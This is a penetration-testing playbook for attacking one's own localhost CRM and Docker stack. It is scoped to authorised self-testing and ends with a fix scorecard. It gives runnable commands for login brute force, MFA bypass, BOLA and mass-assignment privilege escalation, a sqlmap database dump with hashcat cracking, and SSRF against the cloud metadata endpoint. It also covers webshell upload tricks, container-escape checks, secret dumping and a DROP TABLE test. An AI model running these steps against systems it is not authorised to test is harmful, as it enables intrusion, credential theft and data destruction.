# Arifaa Pack — Offensive Playbook ("take over my own localhost")

**Target:** your own stack at `http://localhost:8000` + its Docker services. You own it → authorized.
**Goal:** act like an attacker, chain weaknesses, and try to reach "game over" (admin / data / host / DB),
then write down exactly how far you got so you can fix it.

> (!) **Legal line.** This is an attacker's kill-chain run **against your own machine only**. The same
> steps against anything you don't own = computer crime. Keep every target `localhost` / `127.0.0.1`.

An attacker doesn't run a checklist — they chain. The flow is always:
**get in → become someone bigger → read/change what you shouldn't → reach the host/DB → prove it.**

---

## PART 1 — The attacker's toolkit (install once)

Minimal kit that actually does the work below. Run on Windows; use WSL2 Ubuntu for the Linux-only ones.

```powershell
# ---- Windows native ----
winget install --id Chocolatey.Chocolatey
choco install -y nmap wireshark trivy gitleaks jq
# Burp Suite Community  -> portswigger.net/burp/communitydownload  (your main weapon)
# Postman               -> you already have it

# ---- Python offensive tools ----
pip install sqlmap        # SQL injection -> DB dump
pip install ssrfmap       # SSRF exploitation
pip install impacket      # protocol/post-exploitation toolkit

# ---- Node ----
npm i -g newman           # replay your Postman collections as attacks

# ---- WSL2 Ubuntu: the Linux-only tools ----
wsl --install -d Ubuntu
#   inside Ubuntu:
sudo apt update && sudo apt install -y hydra ffuf gobuster nikto jwt-tool redis-tools postgresql-client
go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest
git clone https://github.com/PortSwigger/autorize    # Burp extension (load via BApp Store instead)
```

**The 6 that matter most for takeover:**
| Tool | What it buys you in the chain |
|---|---|
| **Burp Suite + Autorize** | Intercept every request; Autorize auto-finds BOLA by replaying as `sales2` |
| **ffuf / gobuster** | Find hidden endpoints (`/admin`, `/internal`, `/debug`) |
| **hydra** | Brute-force / test login rate-limit & lockout |
| **jwt_tool** | Forge / tamper tokens if the signing is weak |
| **sqlmap** | Turn one injectable parameter into a full DB dump |
| **ssrfmap** | Turn a URL field into cloud-credential theft |

---

## PART 2 — The kill-chain, step by step

### STEP 0 — Enumerate the target (know every door)
```bash
# what's listening
nmap -sV -p- 127.0.0.1

# the app's own map — FastAPI hands it to you
curl -s http://localhost:8000/openapi.json | jq -r '.paths | keys[]' > endpoints.txt
curl -s http://localhost:8000/docs            # Swagger UI exposed? note it

# find doors NOT in the docs
ffuf -u http://localhost:8000/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,401,403
ffuf -u http://localhost:8000/api/v1/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt
```
**You now have:** every endpoint, which need auth, and any hidden admin/debug routes.

---

### STEP 1 — Get a foothold (become a logged-in user)
You have test creds, but *attack the login as if you didn't*:
```bash
# A) Is there any rate limit / lockout? (your 'lockout' user is built for this)
hydra -l lockout@example.com -P /usr/share/wordlists/rockyou.txt \
  127.0.0.1 -s 8000 http-post-form \
  "/api/v1/auth/login:email=^USER^&password=^PASS^:F=Invalid"
#   -> if it never locks / never 429s = Broken Authentication (foothold by guessing)

# B) MFA bypass — the real prize. Log in with password, then BEFORE submitting TOTP,
#    try to call an authed endpoint with whatever token the password step gave you:
curl -s -X POST localhost:8000/api/v1/auth/login -d '{"email":"sales1@example.com","password":"TestPass-2026!"}' -H 'Content-Type: application/json'
#    take any token returned and hit a protected route:
curl -s localhost:8000/api/v1/clients -H "Authorization: Bearer <token-from-password-step>"
#    -> 200 = MFA is skippable = full auth bypass
```
Also with a **valid** token (the normal path), inspect it:
```bash
jwt_tool <token>          # is it a JWT? weak alg (none/HS256 with guessable secret)? long expiry?
```
**You now have:** a valid session token as `sales1`. Foothold achieved.

---

### STEP 2 — Privilege escalation (become someone bigger)
This is where most CRM takeovers actually happen.

**2a. Horizontal — BOLA/IDOR (read other users' data):**
```bash
# as sales1, note one of your client IDs, then as sales2 request sales1's ID:
curl -s localhost:8000/api/v1/clients/<sales1_client_id> -H "Authorization: Bearer <sales2_token>"
#   200 + sales1's data = BOLA. Now script it across ALL ids = mass data theft.
```
> In Burp: load **Autorize**, set the low-priv (`sales2`) token, then browse as `sales1`.
> Autorize flags every request that still succeeds with the wrong token — finds all BOLA at once.

**2b. Vertical — become admin:**
```bash
# as a plain sales user, call admin-only routes you found in STEP 0:
curl -s -X POST localhost:8000/api/v1/admin/users -H "Authorization: Bearer <sales_token>" ...
#   anything other than 403 = Broken Function-Level Authorization
```

**2c. Mass assignment — promote yourself (the cleanest takeover):**
```bash
curl -s -X PATCH localhost:8000/api/v1/users/me \
  -H "Authorization: Bearer <sales_token>" -H 'Content-Type: application/json' \
  -d '{"role":"admin","is_verified":true}'
#   then re-read yourself; if role=admin "stuck", you just took over the app.
```
**You now have (if any worked):** admin, or every user's data. Application-level takeover.

---

### STEP 3 — Injection → database dump (read everything)
```bash
# point sqlmap at any parameter that filters/sorts/searches:
sqlmap -u "http://localhost:8000/api/v1/clients?search=x&sort=name" \
  --headers="Authorization: Bearer <token>" --batch --level=3 --risk=2 \
  --dbs                      # list databases
sqlmap ... -D pack_crm --tables
sqlmap ... -D pack_crm -T users --dump   # dump password hashes
```
Then crack what you dumped (proves hash strength):
```bash
hashcat -m 3200 hashes.txt rockyou.txt    # 3200 = bcrypt
```
**You now have:** raw DB contents / credentials. Data-layer takeover.

---

### STEP 4 — SSRF → cloud credential theft (reach the infrastructure)
Any endpoint that fetches a URL you give it (webhooks, image-from-URL, CMS import, WhatsApp callbacks):
```bash
# make the SERVER fetch internal targets it shouldn't:
curl -s -X POST localhost:8000/<url-taking-endpoint> -H "Authorization: Bearer <token>" \
  -d '{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}'
#   returns AWS creds? -> you now have the server's cloud identity.
curl ... -d '{"url":"http://localhost:6379"}'     # poke internal Redis
ssrfmap -r request.txt -p url -m readfiles,portscan,aws
```
**You now have:** internal network access / cloud keys. Infra-layer takeover.

---

### STEP 5 — File upload → remote code execution (own the server)
Where uploads exist (`test-media/` proves they do):
```bash
# 1. extension bypass: shell.php renamed shell.jpg, or double ext shell.php.jpg
# 2. content bypass: valid JPEG magic bytes + PHP payload appended
# 3. SVG with <script> for stored XSS against admins viewing it
# 4. path traversal filename: "../../app/main.py" to overwrite code
curl -s -X POST localhost:8000/<upload> -H "Authorization: Bearer <token>" \
  -F "file=@shell.jpg;type=image/jpeg"
#   then try to reach/execute the stored file's URL. Execution = RCE.
```
**You now have (if it executes):** code execution on the app container. Server takeover.

---

### STEP 6 — Container & host (break out, reach the box)
Once you have RCE or local shell access, check if the container is a stepping stone to the host:
```bash
trivy image kairox/app:local          # known CVEs to exploit for escape
# inside a shell on the container:
id                                    # are you root in the container?
mount | grep docker.sock              # docker.sock mounted? = instant host root
env | grep -iE "KEY|SECRET|PASSWORD"  # secrets handed to the container
cat /proc/1/cgroup                    # confirm you're containerized
```
**You now have (if docker.sock or a kernel CVE):** the host. Full takeover.

---

### STEP 7 — Database takeover (the "so what" test)
Prove the blast radius if the app's DB user is stolen:
```bash
# connect as the APP role (not postgres) using the DSN creds from STEP 6's env dump:
psql "postgresql://pack_crm_app:dev@127.0.0.1:5432/pack_crm"
\du                        -- am I superuser? (should be NO)
DROP TABLE clients;        -- can I destroy data? (should FAIL)
\c pack_automation         -- can I jump to another tenant's DB? (should FAIL)
SELECT * FROM users;       -- how much can one stolen app account read?
```
**This answers the key question:** *"If one service account leaks, what's gone?"*

---

## PART 3 — Scorecard: did you "take over"?

Mark how far the chain got. Each ✅ is a finding to fix.

| Layer | "Takeover" proof | Reached? |
|---|---|---|
| Auth | Logged in without valid MFA, or brute-forced a password | ☐ |
| App (horizontal) | Read another user's data via BOLA | ☐ |
| App (vertical) | Became admin via mass-assignment or missing role check | ☐ |
| Data | Dumped a DB table via SQLi | ☐ |
| Infra | Got cloud/internal access via SSRF | ☐ |
| Server | RCE via file upload | ☐ |
| Host | Escaped container to the host | ☐ |
| DB | App role could drop tables / cross tenants | ☐ |

**Then fix each reached row** using Section 6 of `SECURITY-TESTING-GUIDE.md`, and re-run the exact
same step until it fails. A fix isn't real until the attack that proved it no longer works.

---

## PART 4 — Fastest path for YOU (start here, highest payoff)
1. `openapi.json` → `endpoints.txt` (STEP 0) — 5 min, free map.
2. **Burp + Autorize with `sales1`/`sales2`** (STEP 2a) — this alone finds your most likely real bug.
3. **Mass-assignment promote to admin** (STEP 2c) — one curl, catastrophic if it works.
4. **MFA bypass** (STEP 1B) — one curl, catastrophic if it works.
5. Everything else after those four.

> Practice the whole chain on **OWASP Juice Shop** first (`docker run -d -p 3000:3000 bkimminich/juice-shop`)
> so you recognise each step before running it against Arifaa.
